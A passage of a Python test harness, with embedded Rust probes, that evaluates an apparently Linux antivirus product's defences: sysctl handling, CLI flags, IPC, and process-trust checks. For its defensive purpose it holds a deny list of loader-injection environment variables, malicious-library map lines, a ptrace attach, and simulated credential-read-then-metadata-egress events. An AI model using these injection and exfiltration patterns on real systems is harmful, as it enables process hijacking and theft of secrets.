    defended_1c02 = (eof_result is False)
    out["L5R3-1C-02"] = {
        "defended": defended_1c02,
        "passed": defended_1c02,
        "root_cause_id": None if defended_1c02 else "RC-22",
        "evidence": (
            f"KVM live AF_UNIX SOCK_SEQPACKET server closing immediately without b'ok' (EOF b'', exact hearthd "
            f"service.rs:1189 peer-rejection behavior): hearth_mesh.send_wall_cue_ipc() returned {eof_result} "
            f"(expected False; hearth_mesh.py:1760 `if reply and reply.strip() != b'ok'` treats empty EOF b'' as True!)."
        ),
    }

    # --- 6. L5R3-1E-01: RC-18 setup_core sysctl preservation / managed update / remove / symlink / shell guard ---
    with tempfile.TemporaryDirectory(prefix="l5r3_1e01_") as td:
        d = Path(td)
        d.chmod(0o755)
        canon = sc.quiet_shield_sysctl_bytes()
        custom_b = b"# Local operator override - do not overwrite\nkernel.yama.ptrace_scope = 0\n"
        stale_new = b"# Managed by HearthAV Quiet Shield\nkernel.yama.ptrace_scope = 2\n"
        stale_old = b"# HearthAV Quiet Shield (Phase 1)\nkernel.yama.ptrace_scope = 2\n"

        f_custom = d / "custom.conf"
        f_custom.write_bytes(custom_b)
        prev_c = sc.install_quiet_shield_sysctl(target=f_custom, apply=False)
        inst_preserves_custom = (f_custom.read_bytes() == custom_b) and (prev_c == custom_b)
        rem_c = sc.remove_quiet_shield_sysctl(target=f_custom)
        rem_preserves_custom = (rem_c is False) and f_custom.is_file() and (f_custom.read_bytes() == custom_b)

        f_m1 = d / "managed1.conf"
        f_m1.write_bytes(stale_new)
        sc.install_quiet_shield_sysctl(target=f_m1, apply=False)
        upd_m1 = (f_m1.read_bytes() == canon)
        rem_m1 = sc.remove_quiet_shield_sysctl(target=f_m1) and (not f_m1.exists())

        f_m2 = d / "managed2.conf"
        f_m2.write_bytes(stale_old)
        sc.install_quiet_shield_sysctl(target=f_m2, apply=False)
        upd_m2 = (f_m2.read_bytes() == canon)
        rem_m2 = sc.remove_quiet_shield_sysctl(target=f_m2) and (not f_m2.exists())

        # Symlink & hardlink rejection
        f_sym_src = d / "sym_src.conf"
        f_sym_src.write_bytes(stale_new)
        f_sym = d / "sym.conf"
        os.symlink(f_sym_src, f_sym)
        f_hl_a = d / "hl_a.conf"
        f_hl_a.write_bytes(stale_new)
        os.link(f_hl_a, d / "hl_b.conf")

        def _raises_val(fn: Any) -> bool:
            try:
                fn()
                return False
            except ValueError:
                return True

        sym_rej = _raises_val(lambda: sc.install_quiet_shield_sysctl(target=f_sym, apply=False)) and (not sc.remove_quiet_shield_sysctl(target=f_sym))
        hl_rej = _raises_val(lambda: sc.install_quiet_shield_sysctl(target=f_hl_a, apply=False)) and (not sc.remove_quiet_shield_sysctl(target=f_hl_a))

        # Verify install-hearthav.sh:4095 --no-sysctl managed-header guard via real bash
        install_sh = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8")
        idx_ns = install_sh.index("WANT_SYSCTL -eq 0")
        ns_block = install_sh[idx_ns:idx_ns + 360]
        shell_has_guard = "grep -qE '^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))'" in ns_block
        f_sh_custom = d / "sh_custom.conf"
        f_sh_custom.write_bytes(custom_b)
        f_sh_managed = d / "sh_managed.conf"
        f_sh_managed.write_bytes(stale_new)
        bash_pred = (
            'if [[ -f "$1" && ! -L "$1" ]] && '
            'grep -qE \'^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))\' "$1" 2>/dev/null; '
            'then echo RM; else echo KEEP; fi'
        )
        r_sh_c = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sh_custom)], capture_output=True, text=True, check=True).stdout.strip()
        r_sh_m = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sh_managed)], capture_output=True, text=True, check=True).stdout.strip()
        shell_guard_ok = shell_has_guard and (r_sh_c == "KEEP") and (r_sh_m == "RM")

    defended_1e01 = inst_preserves_custom and rem_preserves_custom and upd_m1 and rem_m1 and upd_m2 and rem_m2 and sym_rej and hl_rej and shell_guard_ok
    out["L5R3-1E-01"] = {
        "defended": defended_1e01,
        "passed": defended_1e01,
        "root_cause_id": None if defended_1e01 else "RC-18",
        "evidence": (
            f"KVM RC-18 sysctl guards: install_preserves_custom={inst_preserves_custom}, remove_preserves_custom={rem_preserves_custom}, "
            f"updates_managed={upd_m1}, removes_managed={rem_m1}, updates_legacy_phase1={upd_m2}, removes_legacy_phase1={rem_m2}, "
            f"symlink_rejected={sym_rej}, hardlink_rejected={hl_rej}, install-hearthav.sh:4095 --no-sysctl guard={shell_guard_ok} (custom={r_sh_c}, managed={r_sh_m})."
        ),
    }

    # --- 7. L5R3-1E-02: RC-18 setup_plan -> setup_desktop.admin_core -> setup_core wiring ---
    opts_yes = sp.Options(True, True, False, "off", "off")
    args_yes = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=False)
    sp.apply_quiet_shield_args(opts_yes, args_yes, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    opts_no = sp.Options(True, True, False, "off", "off")
    args_no = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=True)
    sp.apply_quiet_shield_args(opts_no, args_no, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    plan_ok = (opts_yes.quiet_shield_sysctl is True) and (opts_no.quiet_shield_sysctl is False)

    # Capture exact argv emitted by setup_desktop.admin_core(..., quiet_shield_sysctl=True/False)
    captured_cmds: list[list[str]] = []
    orig_auth = sd._authorization
    orig_run = sd.subprocess.run
    orig_payload = sd.PAYLOAD
    with tempfile.TemporaryDirectory(prefix="l5r3_1e02_") as td:
        fake_payload = Path(td) / "payload.bin"
        fake_payload.write_bytes(b"")
        try:
            sd._authorization = lambda _g: ["/usr/bin/pkexec"]
            sd.PAYLOAD = fake_payload
            def _fake_run(cmd: list[str], **_kw: Any) -> Any:
                captured_cmds.append(list(cmd))
                return SimpleNamespace(returncode=0, stdout="")
            sd.subprocess.run = _fake_run
            g_stub = SimpleNamespace(step=lambda *_a, **_k: None, log=lambda *_a, **_k: None, stream_output=False)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=True)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=False)
        finally:
            sd._authorization = orig_auth
            sd.subprocess.run = orig_run
            sd.PAYLOAD = orig_payload
    admin_emits = (len(captured_cmds) == 2) and ("--quiet-shield-sysctl" in captured_cmds[0]) and ("--quiet-shield-sysctl" not in captured_cmds[1])

    # Verify setup_core.change() & _serve() signatures + AST threading to publish_ready()
    ch_sig = inspect.signature(sc.change)
    sv_sig = inspect.signature(sc._serve)
    pr_sig = inspect.signature(sc.publish_ready)
    sc_src = (HEARTH_ROOT / "src/setup/setup_core.py").read_text(encoding="utf-8")
    tree = ast.parse(sc_src)
    pr_passes_qs = False
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) and node.func.id == "publish_ready":
            for kw in node.keywords:
                if kw.arg == "quiet_shield_sysctl" and isinstance(kw.value, ast.Name) and kw.value.id == "quiet_shield_sysctl":
                    pr_passes_qs = True
    core_threads = (
        ch_sig.parameters["quiet_shield_sysctl"].default is False
        and sv_sig.parameters["quiet_shield_sysctl"].default is False
        and pr_sig.parameters["quiet_shield_sysctl"].default is False
        and pr_passes_qs
        and 'elif tok == "--quiet-shield-sysctl":' in sc_src
    )
    defended_1e02 = plan_ok and admin_emits and core_threads
    out["L5R3-1E-02"] = {
        "defended": defended_1e02,
        "passed": defended_1e02,
        "root_cause_id": None if defended_1e02 else "RC-18",
        "evidence": (
            f"KVM RC-18 wiring: setup_plan quiet_shield_sysctl True/False under no_sysctl={plan_ok}, "
            f"setup_desktop.admin_core emits --quiet-shield-sysctl={admin_emits}, "
            f"setup_core __main__->_serve/change->publish_ready threading={core_threads}."
        ),
    }

    # --- 8. L5R3-1E-03: Unseen Generalization — real setup_desktop.py --quiet-shield --no-sysctl --check CLI ---
    cli_proc = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--quiet-shield", "--no-sysctl", "--check"],
        capture_output=True,
        text=True,
        timeout=30,
    )
    cli_stderr = (cli_proc.stderr or "").strip()
    cli_accepts_no_sysctl = ("unrecognized arguments: --no-sysctl" not in cli_stderr) and (cli_proc.returncode != 2)
    out["L5R3-1E-03"] = {
        "defended": cli_accepts_no_sysctl,
        "passed": cli_accepts_no_sysctl,
        "root_cause_id": None if cli_accepts_no_sysctl else "RC-21",
        "evidence": (
            f"KVM live CLI `setup_desktop.py --quiet-shield --no-sysctl --check`: rc={cli_proc.returncode}, "
            f"stderr={cli_stderr[-220:]!r} (setup_plan.py:638 checks getattr(args, 'no_sysctl', False), "
            f"but setup_plan.add_protection_args()/setup_desktop.py never registered --no-sysctl!)."
        ),
    }

    # --- 9. L5R3-1E-04 (Benign Twin): KVM ptrace rc=0, fresh/upgrade opt-outs, 3-manifest byte parity ---
    qs_conf = HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf"
    qs_bytes = qs_conf.read_bytes()
    qs_text = qs_bytes.decode("utf-8")
    userns_safe = not bool(re.search(r"^\s*kernel\.unprivileged_userns_clone\s*=\s*0", qs_text, re.M))
    kvm_scope = Path("/proc/sys/kernel/yama/ptrace_scope").read_text(encoding="utf-8").strip()
    libc = ctypes.CDLL("libc.so.6", use_errno=True)
    libc.ptrace.argtypes = [ctypes.c_ulong, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p]
    libc.ptrace.restype = ctypes.c_long
    child = subprocess.Popen(["/usr/bin/sleep", "5"])
    rc_att = -1
    try:
        rc_att = int(libc.ptrace(16, child.pid, None, None))
        if rc_att == 0:
            os.waitpid(child.pid, 0)
            libc.ptrace(17, child.pid, None, None)
    finally:
        child.kill()
        child.wait(timeout=5)

    old_home = os.environ.get("HOME")
    try:
        with tempfile.TemporaryDirectory(prefix="l5r3_1e04_f_") as td_f:
            os.environ["HOME"] = td_f
            of = sp.Options(True, True, False, "off", "off")
            aq = SimpleNamespace(quiet_shield=True, scanner_only=False, no_autostart=False, no_unified=False, wall=None, gate=None, enhanced=None, inspector=None, auto_quarantine=None, pause_process=None, immune_heal=None)
            sp.apply_quiet_shield_args(of, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=False)
            pf = sd.protection_plan(of, aq)
            fresh_ok = (pf.enhanced is False) and (pf.immune_heal is True) and (of.wall == "autonomous") and (of.gate == "enforce")
        with tempfile.TemporaryDirectory(prefix="l5r3_1e04_u_") as td_u:
            os.environ["HOME"] = td_u
            su = Path(td_u) / ".local/state/hearthav-desktop"
            su.mkdir(parents=True, mode=0o700)
            sv = dict(ps.DEFAULTS)
            sv["immune_heal"] = False
            sv.update(prefs.ENHANCED)
            pfile = su / ps.NAME
            pfile.write_text(json.dumps(sv), encoding="utf-8")
            pfile.chmod(0o600)
            ou = sp.Options(True, True, False, "off", "off")
            sp.apply_quiet_shield_args(ou, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=True)
            pu = sd.protection_plan(ou, aq)
            upg_ok = (ou.wall == "off") and (ou.gate == "off") and (pu.immune_heal is False) and (pu.enhanced is True)
    finally:
        if old_home is not None:
            os.environ["HOME"] = old_home

    passed_1e04_kvm = (rc_att == 0) and userns_safe and fresh_ok and upg_ok
    out["L5R3-1E-04"] = {
        "defended": passed_1e04_kvm,
        "passed": passed_1e04_kvm,
        "root_cause_id": None if passed_1e04_kvm else "RC-10",
        "evidence": (
            f"KVM RC-10 benign twin: ptrace(PTRACE_ATTACH) rc={rc_att} (yama.ptrace_scope={kvm_scope}), "
            f"userns_safe={userns_safe}, fresh_balanced={fresh_ok}, upgrade_optouts_preserved={upg_ok}"
        ),
    }

    return out


# ---------------------------------------------------------------------------
# Modality 4: Ephemeral Offline Docker Rust Probes (/repo:ro, --network none)
# ---------------------------------------------------------------------------
def _build_defenses_r3_snippet(kvm_hi_exec_lines: list[str]) -> str:
    hi_maps_joined = json.dumps(
        "55a000000000-55a000010000 r-xp 00000000 08:01 10 /usr/bin/python3.12\n"
        "7f0000100000-7f0000200000 r-xp 00000000 08:01 11 /usr/lib/x86_64-linux-gnu/libc.so.6\n"
        + "\n".join(kvm_hi_exec_lines)
        + "\n7fff12340000-7fff12342000 r-xp 00000000 00:00 0 [vdso]\n"
    )
    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r3_defenses_probes {
    use super::*;

    #[test]
    fn l5r3_1a_defenses_rc12_and_desktop_libhi_maps() {
        let uid = unsafe { libc::getuid() };
        let base_tmp = std::env::temp_dir().join(format!("l5r3_def_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base_tmp);
        std::fs::create_dir_all(&base_tmp).unwrap();

        // 1. Oversized >64KiB environ & >4KiB cmdline fail closed; exact 64KiB & 4KiB accepted
        let p_env_over = base_tmp.join("env_over");
        let mut e_over = b"PAD=".to_vec();
        e_over.resize(65536, b'A');
        e_over.push(0);
        e_over.extend_from_slice(b"LD_PRELOAD=/tmp/r3.so\0");
        std::fs::write(&p_env_over, &e_over).unwrap();
        let env_over_none = read_proc_bounded(p_env_over.to_str().unwrap(), 65536).is_none();

        let p_env_exact = base_tmp.join("env_exact");
        let mut e_exact = b"PAD=".to_vec();
        e_exact.resize(65536, b'B');
        std::fs::write(&p_env_exact, &e_exact).unwrap();
        let env_exact_some = read_proc_bounded(p_env_exact.to_str().unwrap(), 65536).is_some();

        let p_cmd_over = base_tmp.join("cmd_over");
        std::fs::write(&p_cmd_over, vec![b'x'; 4097]).unwrap();
        let cmd_over_none = read_proc_bounded(p_cmd_over.to_str().unwrap(), 4096).is_none();

        let p_cmd_exact = base_tmp.join("cmd_exact");
        std::fs::write(&p_cmd_exact, vec![b'x'; 4096]).unwrap();
        let cmd_exact_some = read_proc_bounded(p_cmd_exact.to_str().unwrap(), 4096).is_some();

        // 2. All 6 extended forbidden env vars rejected
        let rej_gconv = env_has_forbidden_vars(b"HOME=/home/a\0GCONV_PATH=/tmp/g\0");
        let rej_tunables = env_has_forbidden_vars(b"HOME=/home/a\0GLIBC_TUNABLES=glibc.malloc.check=1\0");
        let rej_hostalias = env_has_forbidden_vars(b"HOME=/home/a\0HOSTALIASES=/tmp/h\0");
        let rej_getconf = env_has_forbidden_vars(b"HOME=/home/a\0GETCONF_DIR=/tmp/c\0");
        let rej_ldaudit = env_has_forbidden_vars(b"HOME=/home/a\0LD_AUDIT=/tmp/a.so\0");
        let rej_pystart = env_has_forbidden_vars(b"HOME=/home/a\0PYTHONSTARTUP=/tmp/p.py\0");
        let all_6_env_rej = rej_gconv && rej_tunables && rej_hostalias && rej_getconf && rej_ldaudit && rej_pystart;

        // 3. status_is_traced
        let traced_rej = status_is_traced(b"Name:\thearth-ctl\nTracerPid:\t1234\nUid:\t1000\n");
        let missing_tracer_rej = status_is_traced(b"Name:\thearth-ctl\nUid:\t1000\n");
        let untraced_ok = !status_is_traced(b"Name:\thearth-ctl\nTracerPid:\t0\nUid:\t1000\n");

        // 4. maps_has_untrusted_exec adversarial rejections vs clean benign twin
        let rej_tmp = maps_has_untrusted_exec(b"7f000000-7f001000 r-xp 00000000 08:01 1 /tmp/evil.so\n");
        let rej_home = maps_has_untrusted_exec(b"7f000000-7f001000 r-xp 00000000 08:01 2 /home/alice/evil.so\n");
        let rej_memfd = maps_has_untrusted_exec(b"7f000000-7f001000 r-xp 00000000 00:01 3 /memfd:jit\n");
        let rej_deleted = maps_has_untrusted_exec(b"7f000000-7f001000 r-xp 00000000 08:01 4 /usr/lib/foo.so (deleted)\n");
        let clean_maps_ok = !maps_has_untrusted_exec(
            b"555555554000-555555560000 r-xp 00000000 08:01 10 /usr/bin/hearth-ctl\n\
              7f0000100000-7f0000200000 r-xp 00000000 08:01 11 /usr/lib/x86_64-linux-gnu/libc.so.6\n\
              7fff12340000-7fff12342000 r-xp 00000000 00:00 0 [vdso]\n\
              7f0000300000-7f0000301000 r-xp 00000000 00:00 0\n"
        );

        // 5. is_verified_desktop_user_entrypoint_under: test ALL 5 symlink positions + clean real chain
        let mk_chain = |tag: &str, sym_pos: &str| -> bool {
            let root = base_tmp.join(tag);
            std::fs::create_dir_all(&root).unwrap();
            let target_dir = root.join("real_target");
            std::fs::create_dir_all(&target_dir).unwrap();
            let decoy = root.join("decoy_home");
            std::fs::create_dir_all(decoy.join(".local/share/hearthav-desktop")).unwrap();
            std::fs::write(decoy.join(".local/share/hearthav-desktop/.desktop-install"), b"1").unwrap();
            let home = root.join("home_u");
            if sym_pos == "home" {
                std::os::unix::fs::symlink(&decoy, &home).unwrap();
            } else {
                std::fs::create_dir_all(&home).unwrap();
                let local = home.join(".local");
                if sym_pos == ".local" {
                    std::os::unix::fs::symlink(decoy.join(".local"), &local).unwrap();
                } else {
                    std::fs::create_dir_all(&local).unwrap();
                    let share = local.join("share");
                    if sym_pos == "share" {
                        std::os::unix::fs::symlink(decoy.join(".local/share"), &share).unwrap();
                    } else {
                        std::fs::create_dir_all(&share).unwrap();
                        let hd = share.join("hearthav-desktop");
                        if sym_pos == "hearthav-desktop" {
                            std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop"), &hd).unwrap();
                        } else {
                            std::fs::create_dir_all(&hd).unwrap();
                            let mk = hd.join(".desktop-install");
                            if sym_pos == ".desktop-install" {
                                std::os::unix::fs::symlink(decoy.join(".local/share/hearthav-desktop/.desktop-install"), &mk).unwrap();
                            } else {
                                std::fs::write(&mk, b"1").unwrap();
                            }
                        }
                    }
                }
            }
            let hstr = home.to_str().unwrap();
            let script = format!("{hstr}/.local/share/hearthav-desktop/monitor.py");
            is_verified_desktop_user_entrypoint_under(hstr, &script, uid)
        };
        let sym_home_rej = !mk_chain("c_home", "home");
        let sym_local_rej = !mk_chain("c_local", ".local");
        let sym_share_rej = !mk_chain("c_share", "share");
        let sym_hd_rej = !mk_chain("c_hd", "hearthav-desktop");
        let sym_marker_rej = !mk_chain("c_mark", ".desktop-install");
        let clean_chain_acc = mk_chain("c_clean", "none");

        // RC-01 prior regression check
        let rc01_ok = is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/usr/lib/hearthav/hearthav\0monitor\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0/usr/lib/hearthav/hearthav\0", 1000)
            && !is_verified_alerts_exe("/usr/bin/python3", b"/usr/bin/python3\0-I\0/home/alice/.local/share/hearthav-desktop/hearthav\0", 1000);

        // 6. L5R3-1A-04 Unseen Benign Twin: real KVM /proc/self/maps with ~/.local/share/hearthav-desktop/libhi_core.so
        let desktop_hi_maps: &str = __HI_MAPS_JSON__;
        let desktop_hi_maps_accepted = !maps_has_untrusted_exec(desktop_hi_maps.as_bytes());

        let _ = std::fs::remove_dir_all(&base_tmp);

        println!(
            "L5R3_RUST:L5R3-1A-01:{{\"env_over_none\":{},\"cmd_over_none\":{},\"all_6_env_rej\":{},\"traced_rej\":{},\"missing_tracer_rej\":{},\"rej_tmp\":{},\"rej_home\":{},\"rej_memfd\":{},\"rej_deleted\":{}}}",
            env_over_none, cmd_over_none, all_6_env_rej, traced_rej, missing_tracer_rej, rej_tmp, rej_home, rej_memfd, rej_deleted
        );
        println!(
            "L5R3_RUST:L5R3-1A-02:{{\"sym_home_rej\":{},\"sym_local_rej\":{},\"sym_share_rej\":{},\"sym_hd_rej\":{},\"sym_marker_rej\":{},\"clean_chain_acc\":{},\"rc01_ok\":{}}}",
            sym_home_rej, sym_local_rej, sym_share_rej, sym_hd_rej, sym_marker_rej, clean_chain_acc, rc01_ok
        );
        println!(
            "L5R3_RUST:L5R3-1A-03:{{\"clean_maps_ok\":{},\"untraced_ok\":{},\"env_exact_some\":{},\"cmd_exact_some\":{}}}",
            clean_maps_ok, untraced_ok, env_exact_some, cmd_exact_some
        );
        println!(
            "L5R3_RUST:L5R3-1A-04:{{\"clean_chain_acc\":{},\"desktop_hi_maps_accepted\":{}}}",
            clean_chain_acc, desktop_hi_maps_accepted
        );
    }
}
'''
    return tpl.replace("__HI_MAPS_JSON__", hi_maps_joined)


def _build_hearthd_wall_r3_snippet(wire_frames: dict[str, str], num_peer_hash: int) -> str:
    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r3_hearthd_wall_probes {
    use super::*;
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: hearth_abi::Kind, class: hearth_abi::Class, ts: u64, dst: [u8; 4], port: u16) -> hearth_abi::Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
        b[24..32].copy_from_slice(&4u64.to_le_bytes());
        b[32..40].copy_from_slice(&(700u64 + pid as u64).to_le_bytes());
        b[48..52].copy_from_slice(&pid.to_le_bytes());
        b[56..60].copy_from_slice(&7u32.to_le_bytes());
        b[60] = kind as u8;
        b[64] = class as u8;
        b[68..72].copy_from_slice(&uid.to_le_bytes());
        b[72..78].copy_from_slice(b"r3wire");
        if matches!(kind, hearth_abi::Kind::Connect | hearth_abi::Kind::Sendmsg) {
            b[104..108].copy_from_slice(&dst);
            b[120..122].copy_from_slice(&port.to_le_bytes());
            b[122] = 2;
            b[123] = 6;
        }
        hearth_abi::Event::parse(&b).expect("valid r3 ev")
    }

    #[test]
    fn l5r3_1c_01_four_wire_frames_and_live_enforcement() {
        let mut wall = Wall::for_mesh_test();
        let ts = 20 * SECOND;
        let f_scr: &str = __F_SCR__;
        let f_hold: &str = __F_HOLD__;
        let f_num: &str = __F_NUM__;
        let f_str: &str = __F_STR__;
        let acc_scr = wall.apply_mesh_cue(1000, f_scr.as_bytes(), ts);
        let acc_hold = wall.apply_mesh_cue(1000, f_hold.as_bytes(), ts);
        let acc_num = wall.apply_mesh_cue(1000, f_num.as_bytes(), ts);
        let acc_str = wall.apply_mesh_cue(1000, f_str.as_bytes(), ts);

        let eng = wall.engine.as_mut().expect("engine");
        let dst_other_ip = Ipv4Addr::new(198, 51, 100, 19);
        let mk_ws = |pid: u32, start: u64, cookie: u64, dst: Ipv4Addr, port: u16, taints: u32, t: u64| hearth_abi::WallSample {
            ts: t, pid, uid: 1000, start, cgroup: 4, cookie, lineage: start ^ (u64::from(pid) << 32),
            dev: 7, ino: 700u64 + pid as u64, generation: 0, taint_flags: taints, zone_id: 0,
            remote: IpAddr::V4(dst), local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
            port, local_port: 51111, protocol: 6, seq: 0, ingress: false, tcp_flags: 0x18,
            payload_len: 1024, payload: Vec::new(),
        };

        // 1. Trigger live wall.mesh_egress_scrutiny on pid=5150 (elevates clean Role::Developer + cred + metadata to Sever)
        let ex_scr = mk_ev(1000, 5150, 51500, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0);
        eng.exec_provenance(&ex_scr, "/usr/bin/git");
        eng.event(&ex_scr);
        eng.event(&mk_ev(1000, 5150, 51500, hearth_abi::Kind::Open, hearth_abi::Class::Credential, ts + 200, [0; 4], 0));
        eng.sample(&mk_ws(5150, 51500, 7701, Ipv4Addr::new(169, 254, 169, 254), 80, 0, ts + SECOND));
        let mut trig_scrutiny = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_scrutiny") && d.level == hearth_wall::Level::Sever {
                trig_scrutiny = true;
            }
        }

        // 2. Trigger live wall.mesh_egress_hold (Level::Sever) on pid=5151 via socket sample
        eng.event(&mk_ev(1000, 5151, 51510, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.sample(&mk_ws(5151, 51510, 7702, dst_other_ip, 443, 0, ts + SECOND));
        let mut trig_hold_sever = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.mesh_egress_hold") && d.level == hearth_wall::Level::Sever {
                trig_hold_sever = true;
            }
        }

        // 3. Trigger live wall.watch_ioc via numeric target_peer (203.0.113.55:9443)
        eng.event(&mk_ev(1000, 5152, 51520, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 5152, 51520, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [203, 0, 113, 55], 9443));
        let mut trig_ioc_num = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_ioc_num = true;
            }
        }

        // 4. Trigger live wall.watch_ioc via string "203.0.113.44:8443"
        eng.event(&mk_ev(1000, 5153, 51530, hearth_abi::Kind::Exec, hearth_abi::Class::Other, ts + 100, [0; 4], 0));
        eng.event(&mk_ev(1000, 5153, 51530, hearth_abi::Kind::Connect, hearth_abi::Class::Tcp, ts + SECOND, [203, 0, 113, 44], 8443));
        let mut trig_ioc_str = false;
        while let Some(d) = eng.pop() {
            if d.factors.contains(&"wall.watch_ioc") {
                trig_ioc_str = true;
            }
        }

        let num_key_match = wall.has_mesh_watch_ioc(__NUM_HASH__u64, ts + SECOND);
        let str_ep_match = wall.has_mesh_watch_ioc(hearth_wall::watch_ioc_key(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 44)), 8443), ts + SECOND);
        println!(
            "L5R3_RUST:L5R3-1C-01:{{\"acc_scr\":{},\"acc_hold\":{},\"acc_num\":{},\"acc_str\":{},\"trig_scrutiny\":{},\"trig_hold_sever\":{},\"trig_ioc_num\":{},\"trig_ioc_str\":{},\"num_key_match\":{},\"str_ep_match\":{}}}",
            acc_scr, acc_hold, acc_num, acc_str, trig_scrutiny, trig_hold_sever, trig_ioc_num, trig_ioc_str, num_key_match, str_ep_match
        );
    }

    #[test]
    fn l5r3_1d_01_rust_uid_boundary_matrix() {
        let ts = 10 * hearth_abi::SECOND;
        let mut acc = 0u32;
        for uid in [60000u32, 60001, 60513, 61184, 65519, 65533] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&44u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&77u64.to_le_bytes());
            b[48..52].copy_from_slice(&88u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r3uid");
            let Ok(ex) = hearth_abi::Event::parse(&b) else { continue; };
            let mut w = hearth_wall::Engine::new(hearth_wall::Mode::Autonomous);
            w.event(&ex);
            let s = hearth_abi::WallSample {
                ts: ts + hearth_abi::SECOND, pid: 88, uid, start: 44, cgroup: 4, cookie: 991,
                lineage: 44 ^ (88u64 << 32), dev: 7, ino: 77, generation: 0,
                taint_flags: hearth_abi::MEMFD, zone_id: 0,
                remote: IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
                local: IpAddr::V4(Ipv4Addr::new(10, 0, 0, 5)),
                port: 80, local_port: 50111, protocol: 6, seq: 0, ingress: false, tcp_flags: 2,
                payload_len: 0, payload: Vec::new(),
            };
            w.sample(&s);
            let Some(dec) = w.pop() else { continue; };
            let plan = responses::Responses::default().plan(&dec, WallMode::Autonomous, ts + hearth_abi::SECOND, std::time::Duration::from_secs(10));
            if dec.level == hearth_wall::Level::Sever && plan.is_some_and(|p| p.action == WallAction::Deny && p.target.uid == uid) {
                acc += 1;
            }
        }
        let mut rej = 0u32;
        for uid in [0u32, 999, 65534, 65535] {
            let mut b = [0u8; 128];
            b[..8].copy_from_slice(&ts.to_le_bytes());
            b[8..16].copy_from_slice(&44u64.to_le_bytes());
            b[24..32].copy_from_slice(&4u64.to_le_bytes());
            b[32..40].copy_from_slice(&77u64.to_le_bytes());
            b[48..52].copy_from_slice(&88u32.to_le_bytes());
            b[56..60].copy_from_slice(&7u32.to_le_bytes());
            b[60] = hearth_abi::Kind::Exec as u8;
            b[64] = hearth_abi::Class::MemfdExec as u8;
            b[68..72].copy_from_slice(&uid.to_le_bytes());
            b[72..77].copy_from_slice(b"r3uid");
            if hearth_abi::Event::parse(&b).is_err() && !hearth_abi::is_user_uid(uid) {
                rej += 1;
            }
        }
        println!("L5R3_RUST:L5R3-1D-01:{{\"rust_acc\":{},\"rust_rej\":{}}}", acc, rej);
    }
}
'''
    return (
        tpl.replace("__F_SCR__", json.dumps(wire_frames.get("scrutiny", "")))
        .replace("__F_HOLD__", json.dumps(wire_frames.get("hold", "")))
        .replace("__F_NUM__", json.dumps(wire_frames.get("watch_ioc_num", "")))
        .replace("__F_STR__", json.dumps(wire_frames.get("watch_ioc_str", "")))
        .replace("__NUM_HASH__", str(num_peer_hash))
    )


RUST_WALL_R3_PROBES = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r3_wall_probes {
    use super::*;
    use hearth_abi::{Class, Kind, INTERPRETER, SECOND, WALL_USER_IMAGE};
    use std::net::{IpAddr, Ipv4Addr};

    fn mk_ev(uid: u32, pid: u32, start: u64, kind: Kind, class: Class, ts: u64, dst: [u8; 4], port: u16, fam: u8, proto: u8) -> Event {
        let mut b = [0u8; 128];
        b[..8].copy_from_slice(&ts.to_le_bytes());
        b[8..16].copy_from_slice(&start.to_le_bytes());
